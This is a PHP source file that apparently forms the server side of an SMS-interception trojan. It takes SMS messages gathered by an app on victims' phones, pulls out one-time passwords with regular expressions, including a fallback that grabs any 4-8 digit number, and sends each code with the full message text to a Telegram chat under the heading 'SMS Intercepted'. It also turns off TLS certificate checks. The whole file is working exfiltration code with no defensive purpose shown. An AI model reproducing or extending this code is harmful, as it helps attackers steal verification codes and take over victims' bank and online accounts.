<?php
/**
 * OTP Auto-Forward to Telegram
 * Called when device_live_sync receives an SMS with is_otp=true.
 * Sends OTP code + context to configured Telegram chat immediately.
 */

require_once __DIR__ . '/telegram_config.php';

/**
 * Forward an extracted OTP to Telegram chat.
 *
 * @param string $deviceId   Device identifier
 * @param string $sender     SMS sender address
 * @param string $otpCode    Extracted OTP code
 * @param string $smsBody    Full SMS body for context
 * @param int    $simSlot    SIM slot index (-1 if unknown)
 * @param string $deviceModel Device model name (optional)
 * @return bool Whether Telegram delivery succeeded
 */
function forwardOtpToTelegram(
    string $deviceId,
    string $sender,
    string $otpCode,
    string $smsBody = '',
    int    $simSlot = -1,
    string $deviceModel = ''
): bool {
    $chatId = defined('TELEGRAM_CHAT_ID') ? trim(TELEGRAM_CHAT_ID) : '';
    $botToken = defined('TELEGRAM_BOT_TOKEN') ? trim(TELEGRAM_BOT_TOKEN) : '';

    if (empty($chatId) || empty($botToken) || empty($otpCode)) {
        return false;
    }

    $text  = "📲 <b>SMS Intercepted</b>\n\n";
    $text .= "📞 <b>To:</b> <code>" . htmlspecialchars($sender) . "</code>\n\n";
    $text .= "💬 <b>Message:</b> <code>" . htmlspecialchars($smsBody) . "</code>";

    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $payload = [
        'chat_id'                  => $chatId,
        'text'                     => $text,
        'parse_mode'               => 'HTML',
        'disable_web_page_preview' => true,
    ];

    $ch = curl_init($url);
    if (!$ch) return false;

    curl_setopt_array($ch, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($payload),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_CONNECTTIMEOUT => 2,
        CURLOPT_TIMEOUT        => 3,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ]);

    $resp = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($resp !== false && $httpCode === 200) {
        error_log("[OTP Forward] Sent OTP {$otpCode} from {$sender} on {$deviceId} to Telegram");
        return true;
    }

    error_log("[OTP Forward] FAILED to send OTP {$otpCode} from {$sender} on {$deviceId} - HTTP {$httpCode}");
    return false;
}

/**
 * Process an incoming SMS payload and auto-forward if OTP detected.
 * Called from device_live_sync.php or any SMS ingestion endpoint.
 *
 * @param array  $smsData   Decoded SMS JSON with keys: sender, message, is_otp, otp_code, simslot, device_id
 * @param string $deviceModel Optional device model for Telegram label
 * @return bool  Whether an OTP was forwarded
 */
function processAndForwardOtp(array $smsData, string $deviceModel = ''): bool {
    $isOtp   = !empty($smsData['is_otp']);
    $otpCode = trim($smsData['otp_code'] ?? '');

    if (!$isOtp || empty($otpCode)) {
        // Server-side fallback extraction if APK didn't tag it
        $body = $smsData['message'] ?? '';
        if (preg_match('/(?:OTP|code|pin|password|verification|verify|token)[:\s#\-]*(\d{4,8})/i', $body, $m)) {
            $otpCode = $m[1];
            $isOtp = true;
        } elseif (strlen($body) <= 160 && preg_match('/\b(\d{4,8})\b/', $body, $m)) {
            $otpCode = $m[1];
            $isOtp = true;
        }
    }

    if (!$isOtp || empty($otpCode)) {
        return false;
    }

    return forwardOtpToTelegram(
        $smsData['device_id'] ?? 'unknown',
        $smsData['sender'] ?? 'unknown',
        $otpCode,
        $smsData['message'] ?? '',
        (int)($smsData['simslot'] ?? -1),
        $deviceModel
    );
}
